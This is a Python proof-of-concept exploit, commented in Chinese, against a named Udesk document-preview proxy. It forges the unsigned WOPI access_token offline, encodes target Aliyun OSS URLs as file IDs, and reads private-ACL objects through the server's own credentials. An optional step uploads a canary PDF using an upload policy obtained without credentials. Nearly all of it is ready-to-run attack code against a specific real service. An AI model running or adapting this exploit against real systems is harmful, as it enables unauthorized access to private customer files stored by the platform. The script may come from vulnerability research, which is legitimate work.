#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Udesk s5 集群 文档预览代理 preview-proxy.s5.udesk.cn
  WOPI 接口零鉴权 + access_token 可离线伪造
  => 以平台(服务端)凭据读取 Aliyun OSS 私有 ACL 对象并原样回显

结论边界（先读，别拿错判据）:
  * 本 s5 部署只按 Aliyun OSS 主机取对象：非 OSS 主机(example.com 等)一律
    500 com.aliyun.oss.OSSException -> 任意外部 URL 抓取(SSRF)在本部署【不成立】。
    s9/s11/s12 (*.udeskglobal.com) 的 SSRF 变体是另一条结论，别混用。
  * 本部署成立的是：知道平台 OSS 桶里对象的 URL/路径，即可让服务端用平台凭据
    读出被设为 private ACL 的对象，绕过签名 URL 过期与对象私有 ACL。

契约（逆向自客服前端 im_client 的 checkFileCanPreview):
  WOPI 文件 ID = encodeURIComponent(decodeURIComponent(url)).replace(/%2F/g, "/")
                 之后逐字符 charCodeAt(i).toString(16) 拼接
  access_token = hex("oss_" + unix 秒)，无签名；服务端只校验前缀 + 数字 + 时间窗。

用法:
  # 0) 拿上传策略 + 传一个 401B 自控 PDF(private ACL)，打印 signed_url
  python3 udesk_s5_wopi_private_object_read.py \
      --policy-host https://<tenant>.udeskglobal.com \
      --preview    https://preview-proxy.s5.udesk.cn \
      --upload

  # 1) 直接读一个已知 key 的对象（无需上传步骤）
  python3 udesk_s5_wopi_private_object_read.py \
      --preview https://preview-proxy.s5.udesk.cn \
      'https://s5-cs-pub-std.oss-ap-southeast-1.aliyuncs.com/chat_upload/tid<N>/xxx.pdf'

  # 2) 阴性对照（应 400 / 500，用来确认判据没有被代理改写）
  python3 udesk_s5_wopi_private_object_read.py --ts-offset -3600 <url>   # 400 时间戳过期
  python3 udesk_s5_wopi_private_object_read.py https://example.com/robots.txt  # 500 OSSException
"""
import argparse
import hashlib
import io
import sys
import time
from urllib.parse import quote, unquote

import requests


def js_encode_uri_component(s: str) -> str:
    """等价 JS encodeURIComponent（不转义 A-Za-z0-9 - _ . ! ~ * ' ( )）"""
    return quote(s, safe="!~*'()")


def ne(url: str) -> str:
    """目标 URL -> WOPI 文件 ID（逐字符 charCode 十六进制拼接）

    注意：JS charCodeAt 返回 UTF-16 码元；纯 ASCII URL 与 ord() 等价。
    """
    u = js_encode_uri_component(unquote(url))
    u = u.replace("%2F", "/")          # 前端先把 %2F 还原成字面 '/'
    return "".join(format(ord(c), "x") for c in u)


def wopi_token(epoch: int = None) -> str:
    """access_token = hex('oss_<unix 秒>')，无签名，可完全离线构造"""
    ts = int(time.time()) if epoch is None else int(epoch)
    return ("oss_%d" % ts).encode().hex()


def minimal_pdf() -> bytes:
    """约 401 字节的最小合法 PDF，用作 canary"""
    body = (b"%PDF-1.4\n"
            b"1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n"
            b"2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
            b"3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\n"
            b"trailer<</Root 1 0 R>>\n%%EOF\n")
    return body


def step_upload(s: requests.Session, policy_host: str, key: str) -> str:
    """零凭据拿 /spa1/file_upload_policy 的 PostObject 策略，并以 private ACL 上传 canary"""
    r = s.get(policy_host.rstrip("/") + "/spa1/file_upload_policy",
              params={"marking": "client.chat_upload", "key": key}, timeout=30)
    print("[0] policy ->", r.status_code)
    j = r.json()
    print("    bucket=%s host=%s dir=%s acl=%s" %
          (j.get("bucket"), j.get("host"), j.get("dir"), j.get("x-oss-object-acl")))
    obj_key = j.get("dir", "") + key
    files = {"file": (key, io.BytesIO(minimal_pdf()), "application/pdf")}
    data = {
        "key": obj_key,
        "policy": j["policy"],
        "OSSAccessKeyId": j["accessid"],
        "signature": j["signature"],
        "success_action_status": "204",
        "x-oss-object-acl": "private",
    }
    r2 = s.post(j["host"], data=data, files=files, timeout=60)
    print("[1] upload ->", r2.status_code, "ETag=", r2.headers.get("ETag"))
    print("    sha256(local)=", hashlib.sha256(minimal_pdf()).hexdigest())
    return j["host"].rstrip("/") + "/" + obj_key


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--preview", default="https://preview-proxy.s5.udesk.cn")
    ap.add_argument("--policy-host", default="", help="<tenant>.udeskglobal.com（--upload 时必填）")
    ap.add_argument("--upload", action="store_true", help="先零凭据上传 401B canary 再读")
    ap.add_argument("--ts-offset", type=int, default=0, help="token 时间戳偏移秒")
    ap.add_argument("--documents-only", action="store_true", help="只做 /documents 零鉴权签票")
    ap.add_argument("--max-bytes", type=int, default=65536)
    ap.add_argument("url", nargs="?", default="", help="目标对象 URL（--upload 时可省）")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False          # 关键：不吃系统/MITM 代理，否则 302 与错误码会被改写

    url = a.url
    if a.upload:
        if not a.policy_host:
            ap.error("--upload 需要 --policy-host")
        url = step_upload(s, a.policy_host, "kbcanary_%d.pdf" % int(time.time()))
        print("[*] canary url =", url)

    fid = ne(url)
    tok = wopi_token(time.time() + a.ts_offset)
    base = a.preview.rstrip("/")
    print("[*] fileid =", fid)
    print("[*] token  =", tok)

    # ① 零鉴权签票：不带任何 Cookie/Authorization，302 + Location 里带 access_token
    r1 = s.get("%s/preview/wopi/files/%s/documents" % (base, fid),
               allow_redirects=False, timeout=30)
    print("[2] /documents ->", r1.status_code)
    if r1.headers.get("Location"):
        print("    Location:", r1.headers["Location"])
    if a.documents_only:
        return 0

    # ② 用本地伪造的 token 读：200 + content-disposition + 原样 body
    r2 = s.get("%s/preview/wopi/files/%s/contents" % (base, fid),
               params={"access_token": tok}, timeout=90)
    print("[3] /contents  ->", r2.status_code, "len=%d" % len(r2.content),
          "ct=%s" % r2.headers.get("content-type"))
    if r2.headers.get("content-disposition"):
        print("    content-disposition:", r2.headers["content-disposition"])
    print("    sha256(body) =", hashlib.sha256(r2.content).hexdigest())
    print("    body(head 200B) =", r2.content[:200])
    return 0 if r2.status_code == 200 else 1


if __name__ == "__main__":
    sys.exit(main())